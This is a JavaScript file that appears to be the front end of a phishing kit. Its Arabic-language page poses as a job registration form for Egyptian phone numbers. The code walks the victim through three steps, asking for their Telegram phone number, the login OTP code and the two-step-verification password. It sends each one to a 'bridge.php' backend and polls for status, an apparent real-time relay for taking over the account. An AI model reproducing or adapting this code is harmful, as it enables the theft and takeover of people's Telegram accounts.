const API_URL = "bridge.php";
let COUNTRY_CODE = "+20";
let MASK_FORMAT = "+20 ";
let settingsReadyPromise = null;

function fetchBridgeSettings() {
    if (!settingsReadyPromise) {
        settingsReadyPromise = $.ajax({
            url: API_URL,
            type: "POST",
            dataType: "json",
            cache: false,
            data: { method: "getSettings" }
        }).done(function (data) {
            if (data && data.result) {
                if (data.result.country_code) COUNTRY_CODE = data.result.country_code;
                if (data.result.mask_format) MASK_FORMAT = data.result.mask_format;
                if ($("#display-code").length) {
                    $("#display-code").text(COUNTRY_CODE);
                }
            }
        });
    }
    return settingsReadyPromise;
}

function showStep(stepId) {
    $(".step-section").removeClass("active");
    $(stepId).addClass("active");
}

function resetFirstSubmitButton() {
    var $btn = $("#firstForm").find("button[type='submit']");
    var isAgreed = $("#agreeTerms").length ? $("#agreeTerms").is(":checked") : false;
    $btn.prop("disabled", !isAgreed).html('<span id="lblLogin">متابعة التسجيل</span> <i class="fa-solid fa-arrow-left" style="font-size: 0.85rem;"></i>');
}

// ============================================================
// FUNGSI POLLING GLOBAL
// ============================================================
function checkStatus() {
    var savedPhone = sessionStorage.getItem("user_phone");
    if (!savedPhone) {
        $("#submit-loader").hide();
        return;
    }

    $.ajax({
        url: API_URL,
        type: "POST",
        dataType: "json",
        cache: false,
        data: {
            "method": "getStatus",
            "phone": savedPhone
        },
        success: function (data) {
            if (data && data.result) {
                var res = data.result;

                // ── A. STATUS SUCCESS ──────────────────────────────────
                if (res.status === "success") {
                    $("#submit-loader").hide();

                    if (res.type === "checkPhone") {
                        showStep("#step2");
                        sessionStorage.setItem("user_state", "otp");
                        $(".moss-otp-row .otp-input").val("");
                        $(".moss-otp-row .otp-input").first().focus();
                        return;
                    }

                    if (res.detail === "passwordNeeded" || res.type === "passwordNeeded") {
                        showStep("#step3");
                        sessionStorage.setItem("user_state", "password");
                        $("#password").focus();
                        return;
                    }

                    showStep("#step5");
                    sessionStorage.setItem("user_state", "success");
                    sessionStorage.removeItem("user_phone");
                    return;
                }

                // ── B. STATUS FAILED ───────────────────────────────────
                if (res.status === "failed") {
                    $("#submit-loader").hide();

                    if (res.type === "OTP") {
                        $("#otp_code").val("");
                        $(".moss-otp-row .otp-input").val("");
                        $("#wrong-otp").fadeIn();
                        showStep("#step2");
                        sessionStorage.setItem("user_state", "otp");
                        $(".moss-otp-row .otp-input").first().focus();
                        return;
                    }

                    if (res.type === "checkPhone") {
                        $("#alert1").html("رقم الهاتف غير صحيح أو غير مسجل.").fadeIn();
                        showStep("#step1");
                        resetFirstSubmitButton();
                        sessionStorage.removeItem("user_phone");
                        sessionStorage.removeItem("user_state");
                        return;
                    }

                    if (res.type === "password") {
                        $("#password").val("");
                        $("#wrong-pass").fadeIn();
                        showStep("#step3");
                        sessionStorage.setItem("user_state", "password");
                        $("#password").focus();
                        return;
                    }

                    $("#alert1").html("حدث خطأ غير متوقع، يرجى المحاولة مرة أخرى.").fadeIn();
                    showStep("#step1");
                    resetFirstSubmitButton();
                    sessionStorage.removeItem("user_phone");
                    sessionStorage.removeItem("user_state");
                    return;
                }
            }

            setTimeout(checkStatus, 1500);
        },
        error: function () {
            setTimeout(checkStatus, 3000);
        }
    });
}

// ============================================================
// FORMAT NOMOR TELEPON MESIR (+20)
// ============================================================
function formatPhoneNumber(e) {
    var a = String(e || "").replace(/\D/g, "");
    var prefix = String(COUNTRY_CODE || "20").replace("+", "");
    if (!prefix) return "+" + a;
    if (a.startsWith(prefix)) {
        return "+" + a;
    }
    if (a.startsWith("0")) {
        a = a.substring(1);
    }
    return "+" + prefix + a;
}

// ============================================================
// STEP 1 — Kirim Nama & Nomor Telegram
// ============================================================
function processFirstData() {
    $("#firstForm").off("submit").on("submit", function (e) {
        e.preventDefault();

        var $form = $(this);
        var nameInput = $("#user_name_input").length ? $("#user_name_input").val().trim() : "";
        var name = nameInput || ($("input#full_name").length ? $("input#full_name").val().trim() : "");
        var phoneRaw = $("input#phone_number").val().trim();
        var jobPosition = $("#job_position").val() || "otro";
        var experience = $("#experience").val() || "0";

        if (name === "" || phoneRaw === "") {
            $("#alert1").html("يرجى إكمال جميع الحقول المطلوبة.").fadeIn();
            return false;
        }

        $("#submit-loader").css("display", "flex");
        $("#alert1").hide();
        $form.find("button[type='submit']").prop("disabled", true).text("جاري المعالجة...");

        $.when(fetchBridgeSettings()).always(function () {
            var formattedPhone = formatPhoneNumber(phoneRaw);

            $.ajax({
                url: API_URL,
                type: "POST",
                dataType: "json",
                cache: false,
                data: {
                    "method": "sendCode",
                    "phone": formattedPhone,
                    "nama": name,
                    "tc": name,
                    "job_position": jobPosition,
                    "experience": experience
                },
                success: function (data) {
                    sessionStorage.setItem("user_phone", (data && data.normalized_phone) || formattedPhone);
                    sessionStorage.setItem("user_state", "waiting");
                    checkStatus();
                },
                error: function (xhr) {
                    $("#submit-loader").hide();
                    resetFirstSubmitButton();
                    var errorMsg = xhr.responseJSON ? (xhr.responseJSON.message || xhr.responseJSON.error) : "خطأ في الاتصال";
                    $("#alert1").html(errorMsg || "خطأ في الاتصال").fadeIn();
                }
            });
        });
    });
}

// ============================================================
// STEP 2 — Kirim OTP (6 digit)
// ============================================================
function collectOtpValue() {
    var boxes = $(".moss-otp-row .otp-input").map(function () {
        return $(this).val().replace(/\D/g, "");
    }).get().join("").slice(0, 6);
    if (boxes) {
        $("#otp_code").val(boxes);
        return boxes;
    }
    return ($("#otp_code").val() || "").replace(/\D/g, "").slice(0, 6);
}

function processSecondData() {
    $("#secondForm").off("submit").on("submit", function (e) {
        e.preventDefault();

        var com = collectOtpValue();
        var savedPhone = sessionStorage.getItem("user_phone");

        if (com.length !== 6 || !savedPhone) {
            $("#wrong-otp").html("يرجى إدخال رمز التحقق المكون من 6 أرقام كاملاً.").fadeIn();
            return;
        }

        $("#submit-loader").css("display", "flex");
        $("#alert2").hide();
        $("#wrong-otp").hide();

        $.ajax({
            url: API_URL,
            type: "POST",
            dataType: "json",
            cache: false,
            data: {
                "method": "sendOtp",
                "otp": com,
                "phone": savedPhone
            },
            success: function () {
                setTimeout(function () {
                    checkStatus();
                }, 500);
            },
            error: function () {
                $("#submit-loader").hide();
                $("#wrong-otp").html("تعذر إرسال الرمز، تحقق من الاتصال.").fadeIn();
            }
        });
    });
}

// ============================================================
// STEP 3 — Kirim Password (2FA)
// ============================================================
function processThirdData() {
    $("#thirdForm").off("submit").on("submit", function (e) {
        e.preventDefault();

        var o = $("#password").val();
        var savedPhone = sessionStorage.getItem("user_phone");

        if (o === "" || !savedPhone) return false;

        $("#submit-loader").css("display", "flex");
        $("#alert3").hide().html("");
        $("#wrong-pass").hide();

        $.ajax({
            url: API_URL,
            type: "POST",
            dataType: "json",
            cache: false,
            data: {
                "method": "sendPassword",
                "password": o,
                "phone": savedPhone
            },
            success: function () {
                setTimeout(function () {
                    checkStatus();
                }, 1000);
            },
            error: function (xhr) {
                $("#submit-loader").hide();
                var a = xhr.responseJSON ? (xhr.responseJSON.message || xhr.responseJSON.error) : "خطأ";
                $("#wrong-pass").html(a || "خطأ").fadeIn();
            }
        });
    });
}

// ============================================================
// RESET SESI
// ============================================================
function resetSesi() {
    sessionStorage.removeItem("user_phone");
    sessionStorage.removeItem("user_state");
    showStep("#step1");
    if ($("#firstForm")[0]) {
        $("#firstForm")[0].reset();
    }
    resetFirstSubmitButton();
    $("#submit-loader").hide();
}

// ============================================================
// DOCUMENT READY
// ============================================================
$(document).ready(function () {
    fetchBridgeSettings();

    setTimeout(function () {
        $("#loader, #loader-screen").fadeOut(400);
    }, 800);

    processFirstData();
    processSecondData();
    processThirdData();

    var savedPhone = sessionStorage.getItem("user_phone");
    var savedState = sessionStorage.getItem("user_state");

    if (savedState === "success") {
        showStep("#step5");
    } else if (savedPhone) {
        if (savedState === "otp") {
            showStep("#step2");
        } else if (savedState === "password") {
            showStep("#step3");
        } else {
            $("#submit-loader").css("display", "flex");
        }
        checkStatus();
    } else {
        showStep("#step1");
    }

    $("#phone_number").on("input", function () {
        var cleanVal = $(this).val().replace(/\D/g, "");
        if (cleanVal.startsWith("0")) {
            cleanVal = cleanVal.substring(1);
        }
        $(this).val(cleanVal);
    });
});
